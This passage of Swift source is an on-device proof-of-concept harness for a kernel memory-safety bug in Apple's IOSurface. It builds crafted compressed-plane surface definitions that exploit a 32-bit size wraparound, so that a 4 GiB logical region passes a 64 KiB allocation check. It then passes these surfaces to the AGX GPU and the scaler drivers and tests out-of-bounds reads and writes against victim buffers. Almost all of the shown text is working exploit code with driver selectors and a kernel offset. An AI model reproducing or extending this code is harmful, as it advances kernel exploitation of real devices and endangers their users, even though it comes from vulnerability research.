            let v = outBuf.withUnsafeBytes { $0.load(fromByteOffset: i, as: UInt64.self) }
            if v != 0 { nz += 1; lines.append(String(format: "    [+0x%03x] 0x%016x", i, v)) }
        }
        if nz == 0 { lines.append("    (all zero)") }
        lines.append("  first 64 bytes:")
        let dumpLen = min(64, outSz)
        for row in stride(from: 0, to: dumpLen, by: 16) {
            let end = min(row + 16, dumpLen)
            let hex = outBuf[row..<end].map { String(format: "%02x", $0) }.joined(separator: " ")
            lines.append(String(format: "    %03x: %@", row, hex))
        }
        return lines.joined(separator: "\n") + "\n"
    }

    /// F1OOB on-device repro — the IOSurface compressed-plane 32-bit wrap.
    ///
    /// The kernel computes `(DataRegionBytesPerSlice + HeaderRegionBytesPerSlice)
    /// * SliceCount` in 32 bits. With data=0x4000, header=0x40000000, slices=4 the
    /// product is 0x100010000 and truncates to 0x10000, so a 4 GiB + 64 KiB
    /// logical region passes a 0x10000 allocation check. 24A446 has this exact
    /// sequence at 0xfffffff009c42e68 (and 27.2/27.3 carry it unchanged).
    ///
    /// Stage 1 (default): create through both the public IOSurfaceCreate path and
    /// the raw IOSurfaceRoot sel0 XML path the PoC uses (normal, wrap, and a
    /// no-wrap control), on ONE connection kept open. Stage 2 (`f1test agx`):
    /// hand the still-live wrap surface and a plain control to AGXAcceleratorG14P
    /// sel8 with resource type 0x82 and report the GPU VA/span. Keeping the
    /// connection open is required: closing it releases the surface, and AGX then
    /// reports "invalid IOSurface ID".
    private func cmdF1Test(args: [String]) -> String {
        let wantAGX = args.contains("agx")
        let wantGeom = args.contains("geom")

        struct GeomCase {
            let tag: String
            var gw: UInt32 = 64, gh: UInt32 = 64, gbpe: UInt32 = 4
            var alloc: UInt32 = 0x10000
            var slices: UInt32 = 4
            var data: UInt32 = 0x4000, header: UInt32 = 0
            var pw: UInt32 = 64, ph: UInt32 = 64, pbpe: UInt32 = 4, pbpr: UInt32 = 512
            var psize: UInt32 = 0x10000
            var tw: UInt32 = 32, th: UInt32 = 32
            var tilesW: UInt32 = 2, tilesH: UInt32 = 2
            var bptd: UInt32 = 4096, bprt: UInt32 = 8192
            var hdrOff: UInt32 = 0x10000, datOff: UInt32 = 0
            var hdrGroups: UInt32 = 0
            var noPlane: Bool = false
        }

        func xmlGeom(_ c: GeomCase) -> String {
            let head = "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>\(c.gw)</integer>"
                + "<key>IOSurfaceHeight</key><integer>\(c.gh)</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>\(c.gbpe)</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "<key>IOSurfaceAllocSize</key><integer>\(c.alloc)</integer>"
            if c.noPlane {
                return head + "</dict></plist>\n"
            }
            return head
                + "<key>IOSurfaceSliceCount</key><integer>\(c.slices)</integer>"
                + "<key>IOSurfacePlaneInfo</key><array><dict>"
                + "<key>IOSurfacePlaneWidth</key><integer>\(c.pw)</integer>"
                + "<key>IOSurfacePlaneHeight</key><integer>\(c.ph)</integer>"
                + "<key>IOSurfacePlaneBytesPerElement</key><integer>\(c.pbpe)</integer>"
                + "<key>IOSurfacePlaneBytesPerRow</key><integer>\(c.pbpr)</integer>"
                + "<key>IOSurfacePlaneSize</key><integer>\(c.psize)</integer>"
                + "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
                + "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>\(c.data)</integer>"
                + "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>\(c.header)</integer>"
                + "<key>IOSurfacePlaneCompressedTileWidth</key><integer>\(c.tw)</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeight</key><integer>\(c.th)</integer>"
                + "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
                + "<key>IOSurfacePlaneBytesPerTileData</key><integer>\(c.bptd)</integer>"
                + "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>\(c.tilesW)</integer>"
                + "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>\(c.tilesH)</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>\(c.bprt)</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>\(c.hdrOff)</integer>"
                + "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>\(c.datOff)</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>\(c.hdrGroups)</integer>"
                + "</dict></array></dict></plist>\n"
        }

        func xml(headerPerSlice: UInt32, alloc: UInt32 = 0x10000,
                 dataPerSlice: UInt32 = 0x4000, slices: UInt32 = 4) -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>64</integer>"
                + "<key>IOSurfaceHeight</key><integer>64</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "<key>IOSurfaceAllocSize</key><integer>\(alloc)</integer>"
                + "<key>IOSurfaceSliceCount</key><integer>\(slices)</integer>"
                + "<key>IOSurfacePlaneInfo</key><array><dict>"
                + "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
                + "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
                + "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
                + "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
                + "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
                + "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>\(dataPerSlice)</integer>"
                + "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>\(headerPerSlice)</integer>"
                + "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
                + "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
                + "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
                + "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
                + "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
                + "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
                + "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
                + "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
                + "</dict></array></dict></plist>\n"
        }

        func plane(_ header: UInt32) -> [String: Any] {
            return [
                "IOSurfacePlaneWidth": 64,
                "IOSurfacePlaneHeight": 64,
                "IOSurfacePlaneBytesPerElement": 4,
                "IOSurfacePlaneBytesPerRow": 512,
                "IOSurfacePlaneSize": 0x10000,
                "IOSurfacePlaneCompressionType": 4,
                "IOSurfacePlaneDataRegionBytesPerSlice": 0x4000,
                "IOSurfacePlaneHeaderRegionBytesPerSlice": header,
                "IOSurfacePlaneCompressedTileWidth": 32,
                "IOSurfacePlaneCompressedTileHeight": 32,
                "IOSurfacePlaneBytesPerCompressedTileHeader": 8,
                "IOSurfacePlaneBytesPerTileData": 4096,
                "IOSurfacePlaneWidthInCompressedTiles": 2,
                "IOSurfacePlaneHeightInCompressedTiles": 2,
                "IOSurfacePlaneBytesPerRowOfTileData": 8192,
                "IOSurfacePlaneCompressedTileHeaderRegionOffset": 65536,
                "IOSurfacePlaneCompressedTileDataRegionOffset": 0,
                "IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups": 0,
            ]
        }

        func surfaceProps(_ header: UInt32) -> [String: Any] {
            return [
                "IOSurfaceWidth": 64,
                "IOSurfaceHeight": 64,
                "IOSurfaceBytesPerElement": 4,
                "IOSurfacePixelFormat": 1111970369,
                "IOSurfaceAllocSize": 0x10000,
                "IOSurfaceSliceCount": 4,
                "IOSurfacePlaneInfo": [plane(header)],
            ]
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "f1test: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return "f1test: IOKit dlsym missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let callFn = unsafeBitCast(fCM, to: CMFn.self)

        guard let dict = ioMatch("IOSurfaceRoot") else { return "f1test: IOSurfaceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "f1test: IOSurfaceRoot not found\n" }

        // One IOSurfaceRoot connection kept open for the whole test, exactly as
        // the PoC does: create_surface() runs twice on the same conn and the
        // conn stays open through the AGX call. Closing the connection tears the
        // surfaces down, so any later lookup of the returned ID would fail.
        var conn: UInt32 = 0
        guard ioOpen(svc, task, 0, &conn) == 0, conn != 0 else {
            return "f1test: IOSurfaceRoot open failed\n"
        }
        defer { _ = ioClose(conn) }

        // Raw sel0 on that shared connection; it must NOT be closed here.
        func rawCreate(_ x: String, tag: String, _ lines: inout [String]) -> UInt32 {
            let bytes = Array(x.utf8) + [0]
            var sc: UInt64 = 0
            var out = [UInt8](repeating: 0, count: 0xc68)
            var outSz = 0xc68
            var soCnt: UInt32 = 0
            let kr: Int32 = bytes.withUnsafeBytes { src -> Int32 in
                out.withUnsafeMutableBytes { dst -> Int32 in
                    callFn(conn, 0, &sc, 1, src.baseAddress!, bytes.count,
                           nil, &soCnt, dst.baseAddress!, &outSz)
                }
            }
            func rd32(_ off: Int) -> UInt32 {
                guard off >= 0, off + 4 <= out.count else { return 0 }
                return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt32.self) }
            }
            let id = rd32(0x18)
            lines.append(String(format: "  raw sel0 %@: kr=0x%08x outSz=0x%x id=%u",
                                tag, UInt32(bitPattern: kr), outSz, id))
            if kr == 0 {
                lines.append(String(format: "    sliceCount=0x%x headerPerSlice=0x%x dataPerSlice=0x%x planeSize=0x%x",
                                    rd32(0x74), rd32(0x88 + 0x84), rd32(0x88 + 0x80), rd32(0x90)))
            }
            return kr == 0 ? id : 0
        }

        // The PoC's control surface: plain 64x64 BGRA, no plane info.
        func xmlNormal() -> String {
            return "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
                + "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
                + "<plist version=\"1.0\"><dict>"
                + "<key>IOSurfaceWidth</key><integer>64</integer>"
                + "<key>IOSurfaceHeight</key><integer>64</integer>"
                + "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
                + "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
                + "</dict></plist>\n"
        }

        // `f1test scaler [ctrl|src|dst]` — hand crafted compressed-plane
        // surfaces to AppleM2ScalerCSCDriver through IOSurfaceAccelerator.
        // The plane path accepts a logical geometry larger than the allocation
        // (h512k-64k); the question here is whether the scaler's DMA uses the
        // logical H/BPR instead of the allocation length. `src` makes the
        // crafted surface the source (OOB read → dest residue); `dst` makes it
        // the destination (OOB write → victim canary corruption).
        if args.contains("scaler") {
            let mode = args.first(where: { $0 == "ctrl" || $0 == "src" || $0 == "dst" }) ?? "ctrl"
            var out = ["f1test scaler — IOSurfaceAccelerator over crafted plane surfaces",
                       "  mode=\(mode) uid=\(getuid())"]
            guard let sfw = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY) else {
                return "scaler: IOSurface dlopen failed\n"
            }
            defer { dlclose(sfw) }
            guard let pCreate = dlsym(sfw, "IOSurfaceCreate"),
                  let pLookup = dlsym(sfw, "IOSurfaceLookup"),
                  let pLock = dlsym(sfw, "IOSurfaceLock"),
                  let pUnlock = dlsym(sfw, "IOSurfaceUnlock"),
                  let pBase = dlsym(sfw, "IOSurfaceGetBaseAddress"),
                  let pAlloc = dlsym(sfw, "IOSurfaceGetAllocSize") else {
                return "scaler: IOSurface dlsym missing\n"
            }
            typealias SCreate = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
            typealias SLookup = @convention(c) (UInt32) -> UnsafeMutableRawPointer?
            typealias SLock = @convention(c) (UnsafeMutableRawPointer?, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
            typealias SBase = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
            typealias SAlloc = @convention(c) (UnsafeMutableRawPointer?) -> Int
            let sCreate = unsafeBitCast(pCreate, to: SCreate.self)
            let sLookup = unsafeBitCast(pLookup, to: SLookup.self)
            let sLock = unsafeBitCast(pLock, to: SLock.self)
            let sUnlock = unsafeBitCast(pUnlock, to: SLock.self)
            let sBase = unsafeBitCast(pBase, to: SBase.self)
            let sAlloc = unsafeBitCast(pAlloc, to: SAlloc.self)

            var kept: [CFTypeRef] = []
            func makeNormal(_ w: Int, _ h: Int, _ alloc: Int, fill: UInt8?) -> UnsafeMutableRawPointer? {
                let props: [String: Any] = [
                    "IOSurfaceWidth": w, "IOSurfaceHeight": h,
                    "IOSurfaceBytesPerElement": 4,
                    "IOSurfacePixelFormat": 1111970369,
                    "IOSurfaceAllocSize": alloc,
                ]
                guard let ref = sCreate(props as CFDictionary)?.takeRetainedValue() else { return nil }
                kept.append(ref)
                let p = Unmanaged.passUnretained(ref).toOpaque()
                if let f = fill {
                    var seed: UInt32 = 0
                    _ = sLock(p, 0, &seed)
                    if let b = sBase(p) { memset(b, Int32(f), alloc) }
                    _ = sUnlock(p, 0, &seed)
                }
                return p
            }
            func makeCrafted(_ w: UInt32, _ h: UInt32, _ alloc: UInt32,
                             tw: UInt32 = 0x20, th: UInt32 = 0x20,
                             fill: UInt8?) -> UnsafeMutableRawPointer? {
                // Use the exact already-accepted §173 plane layout rather than
                // synthesize a new grid: 64x64, alloc=0x10000, slices=4,
                // data=0x4000, header=0x40000000. Keep the requested logical
                // dimensions in the output so mismatch in this helper is clear.
                let sid = rawCreate(xml(headerPerSlice: 0x40000000,
                                        alloc: alloc, dataPerSlice: 0x4000,
                                        slices: 4),
                                    tag: "scaler-known-wrap-\(w)x\(h)", &out)
                guard sid != 0, let p = sLookup(sid) else { return nil }
                if let f = fill {
                    var seed: UInt32 = 0
                    _ = sLock(p, 0, &seed)
                    if let b = sBase(p) { memset(b, Int32(f), Int(alloc)) }
                    _ = sUnlock(p, 0, &seed)
                }
                return p
            }
            func pageSummary(_ p: UnsafeMutableRawPointer?, _ len: Int, _ byte: UInt8) -> String {
                guard let b = p else { return "base=nil" }
                let n = min(len, 0x20000)
                let hits = (0..<n).reduce(0) { $0 + (b.load(fromByteOffset: $1, as: UInt8.self) == byte ? 1 : 0) }
                return String(format: "base=0x%llx len=0x%x byte[0x%02x]_hits=%d/%d",
                              UInt64(UInt(bitPattern: b)), len, byte, hits, n)
            }
            func residue(_ p: UnsafeMutableRawPointer?, _ len: Int) -> String {
                guard let b = p else { return "base=nil" }
                var nz = 0
                var first = -1
                var hex = ""
                for i in 0..<len {
                    let v = b.load(fromByteOffset: i, as: UInt8.self)
                    if v != 0 {
                        nz += 1
                        if first < 0 { first = i }
                        if hex.count < 64 { hex += String(format: "%02x", v) }
                    }
                }
                return String(format: "nonzero=%d/%d first=0x%x head=%@", nz, len, first, hex)
            }

            // Keep accelerator alive for the whole test.
            guard let afw = dlopen("/System/Library/PrivateFrameworks/IOSurfaceAccelerator.framework/IOSurfaceAccelerator", RTLD_LAZY) else {
                out.append("  accelerator dlopen failed")
                return out.joined(separator: "\n") + "\n"
            }
            defer { dlclose(afw) }
            guard let pAC = dlsym(afw, "IOSurfaceAcceleratorCreate"),
                  let pAT = dlsym(afw, "IOSurfaceAcceleratorTransferSurface") else {
                out.append("  accelerator dlsym missing")
                return out.joined(separator: "\n") + "\n"
            }
            typealias AC = @convention(c) (OpaquePointer?, UInt32, UnsafeMutablePointer<OpaquePointer?>?) -> Int32
            typealias AT = @convention(c) (OpaquePointer, OpaquePointer, OpaquePointer, OpaquePointer?, UnsafeMutablePointer<OpaquePointer?>?) -> Int32
            let accCreate = unsafeBitCast(pAC, to: AC.self)
            let accXfer = unsafeBitCast(pAT, to: AT.self)
            var accel: OpaquePointer? = nil
            let ckr = accCreate(nil, 0, &accel)
            out.append(String(format: "  IOSurfaceAcceleratorCreate kr=0x%08x", UInt32(bitPattern: ckr)))
            guard ckr == 0, let acc = accel else {
                return out.joined(separator: "\n") + "\n"
            }

            if mode == "ctrl" {
                guard let src = makeNormal(64, 96, 0x6000, fill: 0x41),
                      let dst = makeNormal(64, 96, 0x6000, fill: 0x00) else {
                    out.append("  surface alloc failed")
                    return out.joined(separator: "\n") + "\n"
                }
                let kr = accXfer(acc, OpaquePointer(src), OpaquePointer(dst), nil, nil)
                out.append(String(format: "  ctrl transfer 64x96 kr=0x%08x", UInt32(bitPattern: kr)))
                out.append("  dst " + pageSummary(sBase(dst), 0x6000, 0x41))
            } else if mode == "src" {
                // Known-accepted wrapping surface as scaler source; transfer
                // footprint is the ordinary 64x64 image, not an OOB probe.
                guard let src = makeCrafted(64, 64, 0x10000, fill: 0x41),
                      let dst = makeNormal(64, 64, 0x10000, fill: 0x00) else {
                    out.append("  surface alloc failed")
                    return out.joined(separator: "\n") + "\n"
                }
                out.append("  src crafted: \(pageSummary(sBase(src), 0x4000, 0x41))")
                let kr = accXfer(acc, OpaquePointer(src), OpaquePointer(dst), nil, nil)
                out.append(String(format: "  src transfer kr=0x%08x", UInt32(bitPattern: kr)))
                out.append("  dst[0..0x4000) " + pageSummary(sBase(dst), 0x4000, 0x41))
                out.append("  dst[0x4000..0x10000) " + residue(sBase(dst).map { $0 + 0x4000 }, 0xC000))
            } else {
                // Known-accepted wrapping surface as scaler destination.
                var victims: [(String, UnsafeMutableRawPointer?, Int)] = []
                for i in 0..<16 {
                    let v = makeNormal(64, 64, 0x4000, fill: 0xCC)
                    victims.append(("v\(i)", sBase(v), 0x4000))
                }
                guard let src = makeNormal(64, 64, 0x10000, fill: 0x42),
                      let dst = makeCrafted(64, 64, 0x10000, fill: 0x00) else {
                    out.append("  surface alloc failed")
                    return out.joined(separator: "\n") + "\n"
                }
                let kr = accXfer(acc, OpaquePointer(src), OpaquePointer(dst), nil, nil)
                out.append(String(format: "  dst transfer kr=0x%08x", UInt32(bitPattern: kr)))
                out.append("  dst[0..0x4000) " + pageSummary(sBase(dst), 0x4000, 0x42))
                var changed = 0
                for (name, p, len) in victims {
                    guard let p = p else { continue }
                    let hits = (0..<len).reduce(0) { $0 + (p.load(fromByteOffset: $1, as: UInt8.self) == 0x42 ? 1 : 0) }
                    if hits > 0 {
                        changed += 1
                        out.append("  victim \(name) 0x42 hits=\(hits)/\(len)")
                    }
                }
                out.append("  victims with 0x42: \(changed)/\(victims.count)")
            }
            return out.joined(separator: "\n") + "\n"
        }

        var lines = ["f1test — IOSurface compressed-plane 32-bit wrap (PoC F1OOB)", "",
                     "  wrap : header=0x40000000 data=0x4000 slices=4 alloc=0x10000 -> (h+d)*s = 0x100010000 -> 0x10000",
                     "  ctrlw: header=0x4000     data=0x4000 slices=4 alloc=0x10000 -> 0x20000 (must be rejected)",
                     "  normal: plain 64x64 BGRA, no plane info (AGX control)"]

        // Build an AGXAcceleratorG14P sel8 type-0x82 resource for one live
        // IOSurface ID and return (kr, gpuVA, span). Used by `geom agx` to ask
        // whether a huge logical geometry changes the resource length. The
        // caller must keep its IOSurfaceRoot connection open (surface alive).
        func agxSel8Span(_ surfaceID: UInt32) -> (Int32, UInt64, UInt64, UInt32) {
            guard let am = ioMatch("AGXAcceleratorG14P") else { return (-1, 0, 0, 0) }
            let asvc = ioGet(0, am as UnsafeMutableRawPointer?)
            if asvc == 0 { return (-2, 0, 0, 0) }
            var aconn: UInt32 = 0
            let okr = ioOpen(asvc, task, 1, &aconn)
            if okr != 0 || aconn == 0 { return (Int32(okr), 0, 0, 0) }
            defer { _ = ioClose(aconn) }
            var inBuf = [UInt8](repeating: 0, count: 0x100)
            func w32(_ v: UInt32, _ off: Int) {
                inBuf[off] = UInt8(v & 0xff)
                inBuf[off + 1] = UInt8((v >> 8) & 0xff)
                inBuf[off + 2] = UInt8((v >> 16) & 0xff)
                inBuf[off + 3] = UInt8((v >> 24) & 0xff)
            }
            w32(0x82, 0x00)
            w32(0, 0x34)
            w32(surfaceID, 0x38)
            w32(0, 0x3c)
            var out = [UInt8](repeating: 0, count: 0x1000)
            var outSz = 0x1000
            let akr: Int32 = inBuf.withUnsafeBytes { src -> Int32 in
                out.withUnsafeMutableBytes { dst -> Int32 in
                    callFn(aconn, 8, nil, 0, src.baseAddress!, 0x100,
                           nil, nil, dst.baseAddress!, &outSz)
                }
            }
            func rd64(_ off: Int) -> UInt64 {
                guard off + 8 <= out.count else { return 0 }
                return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt64.self) }
            }
            return (akr, rd64(0x00), rd64(0x28), UInt32(truncatingIfNeeded: outSz))
        }

        // `f1test geom` — probe the *primary* geometry product for the same
        // 32-bit truncation the plane-path check has.  The plane's
        // DataRegionBytesPerSlice is validated against w*h*bpe computed in
        // 32 bits (0x9c42dd4), and the slice total against a 32-bit
        // (data+header)*slices (0x9c42e74).  Each case keeps the allocation at
        // 0x4000 and only moves the geometry, so acceptance with a large w/h
        // means the surface's logical geometry is not tied to its buffer.
        if wantGeom {
            guard let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY) else {
                return "f1test geom: IOSurface framework missing\n"
            }
            defer { dlclose(surfKit) }
            typealias LookupFn = @convention(c) (UInt32) -> UnsafeMutableRawPointer?
            typealias SizeFn = @convention(c) (UnsafeMutableRawPointer?) -> Int
            typealias SizeIdxFn = @convention(c) (UnsafeMutableRawPointer?, Int) -> Int
            let lookupFn = dlsym(surfKit, "IOSurfaceLookup").map {
                unsafeBitCast($0, to: LookupFn.self) }
            let widthFn = dlsym(surfKit, "IOSurfaceGetWidth").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let heightFn = dlsym(surfKit, "IOSurfaceGetHeight").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let bpeFn = dlsym(surfKit, "IOSurfaceGetBytesPerElement").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let allocFn = dlsym(surfKit, "IOSurfaceGetAllocSize").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let bprFn = dlsym(surfKit, "IOSurfaceGetBytesPerRow").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let planeCountFn = dlsym(surfKit, "IOSurfaceGetPlaneCount").map {
                unsafeBitCast($0, to: SizeFn.self) }
            let planeWFn = dlsym(surfKit, "IOSurfaceGetWidthOfPlane").map {
                unsafeBitCast($0, to: SizeIdxFn.self) }
            let planeHFn = dlsym(surfKit, "IOSurfaceGetHeightOfPlane").map {
                unsafeBitCast($0, to: SizeIdxFn.self) }
            let planeBprFn = dlsym(surfKit, "IOSurfaceGetBytesPerRowOfPlane").map {
                unsafeBitCast($0, to: SizeIdxFn.self) }

            lines = ["f1test geom — IOSurface primary-geometry 32-bit truncation probe", "",
                     "  f1-exact must be accepted (control = §173 wrap)",
                     "  grid cases keep tilesW = W/tileW, tilesH = H/tileH so the",
                     "  plane grid is self-consistent; only alloc stays small"]

            var cases: [GeomCase] = []
            // No-plane path: is the global W*H*bpe vs alloc check present at
            // all, or is alloc trusted? A normal BGRA surface, no PlaneInfo.
            cases.append(GeomCase(tag: "n64x96-24k", gw: 64, gh: 96, alloc: 0x6000,
                                  noPlane: true))
            cases.append(GeomCase(tag: "n2048x96-768k", gw: 2048, gh: 96, alloc: 0xC0000,
                                  noPlane: true))
            // 2048*524288*4 = 2^32 -> 0 in 32 bits. If the no-plane size check
            // is 32-bit, this is accepted on a 64 KiB allocation.
            cases.append(GeomCase(tag: "n2048x512k-64k", gw: 2048, gh: 0x80000, alloc: 0x10000,
                                  noPlane: true))
            cases.append(GeomCase(tag: "n2048x256k-64k", gw: 2048, gh: 0x40000, alloc: 0x10000,
                                  noPlane: true))
            cases.append(GeomCase(tag: "n2048x1m-64k", gw: 2048, gh: 0x100000, alloc: 0x10000,
                                  noPlane: true))
            // Legitimate large controls with a normal tile-data row stride.
            cases.append(GeomCase(tag: "h4k-32m2", gw: 0x800, gh: 0x1000, alloc: 0x2000000,
                                  data: 0x80, pw: 0x800, ph: 0x1000, pbpr: 0x2000,
                                  psize: 0x2000000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 8,
                                  bptd: 4, bprt: 0x10))
            cases.append(GeomCase(tag: "h8k-64m", gw: 0x800, gh: 0x2000, alloc: 0x4000000,
                                  data: 0x100, pw: 0x800, ph: 0x2000, pbpr: 0x2000,
                                  psize: 0x4000000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x10,
                                  bptd: 4, bprt: 0x10))
            // 2048*0x80000*4 = 2^32 exactly -> 0 in 32 bits, 64 KiB alloc.
            cases.append(GeomCase(tag: "h512k-64k", gw: 0x800, gh: 0x80000, alloc: 0x10000,
                                  slices: 2, data: 0x4000, pw: 0x800, ph: 0x80000, pbpr: 0x2000,
                                  psize: 0x10000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x400,
                                  bptd: 4, bprt: 0x10))
            // 2048*0x40000*4 = 2^31 -> 0x80000000 in 32 bits (must fail).
            cases.append(GeomCase(tag: "h256k-64k", gw: 0x800, gh: 0x40000, alloc: 0x10000,
                                  slices: 2, data: 0x2000, pw: 0x800, ph: 0x40000, pbpr: 0x2000,
                                  psize: 0x10000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x200,
                                  bptd: 4, bprt: 0x10))
            // 2048*0x100000*4 = 2^33 -> 0 in 32 bits.
            cases.append(GeomCase(tag: "h1m-64k", gw: 0x800, gh: 0x100000, alloc: 0x10000,
                                  slices: 2, data: 0x8000, pw: 0x800, ph: 0x100000, pbpr: 0x2000,
                                  psize: 0x10000, tw: 0x200, th: 0x200, tilesW: 4, tilesH: 0x800,
                                  bptd: 4, bprt: 0x10))
            for c in cases {
                let x = xmlGeom(c)
                let gsid = rawCreate(x, tag: c.tag, &lines)
                guard gsid != 0 else { continue }
                guard let look = lookupFn, let ref = look(gsid) else {
                    lines.append("    get: IOSurfaceLookup failed")
                    continue
                }
                func sz(_ f: SizeFn?) -> Int { f?(ref) ?? -1 }
                let w = sz(widthFn), h = sz(heightFn), bpe = sz(bpeFn)
                let al = sz(allocFn), bpr = sz(bprFn), pc = sz(planeCountFn)
                let pw = planeWFn?(ref, 0) ?? -1
                let ph = planeHFn?(ref, 0) ?? -1
                let pbpr = planeBprFn?(ref, 0) ?? -1
                lines.append(String(format: "    get: w=%llu h=%llu bpe=%llu alloc=0x%llx bpr=0x%llx planes=%llu",
                                    UInt64(w), UInt64(h), UInt64(bpe), UInt64(al),
                                    UInt64(bpr), UInt64(pc)))
                lines.append(String(format: "    plane0: w=%llu h=%llu bpr=0x%llx",
                                    UInt64(pw), UInt64(ph), UInt64(pbpr)))
                if wantAGX {
                    let (akr, ga, sp, osz) = agxSel8Span(gsid)
                    lines.append(String(format: "    AGX sel8(type=0x82,sid=%u): kr=0x%08x gpuVA=0x%llx span=0x%llx outSz=0x%x",
                                        gsid, UInt32(bitPattern: akr), ga, sp, osz))
                }
            }
            return lines.joined(separator: "\n") + "\n"
        }

        // Public API path. Keep the accepted wrap ref alive for the whole
        // function so its ID stays valid across the AGX call.
        var publicRef: CFTypeRef?
        var publicSid: UInt32 = 0
        if let surfKit = dlopen("/System/Library/Frameworks/IOSurface.framework/IOSurface", RTLD_LAZY),
           let fCreate = dlsym(surfKit, "IOSurfaceCreate"),
           let fGetID = dlsym(surfKit, "IOSurfaceGetID"),
           let fGetAlloc = dlsym(surfKit, "IOSurfaceGetAllocSize") {
            typealias CreateFn = @convention(c) (CFDictionary) -> Unmanaged<CFTypeRef>?
            typealias GetIDFn = @convention(c) (CFTypeRef) -> UInt32
            typealias GetAllocFn = @convention(c) (CFTypeRef) -> Int
            let createFn = unsafeBitCast(fCreate, to: CreateFn.self)
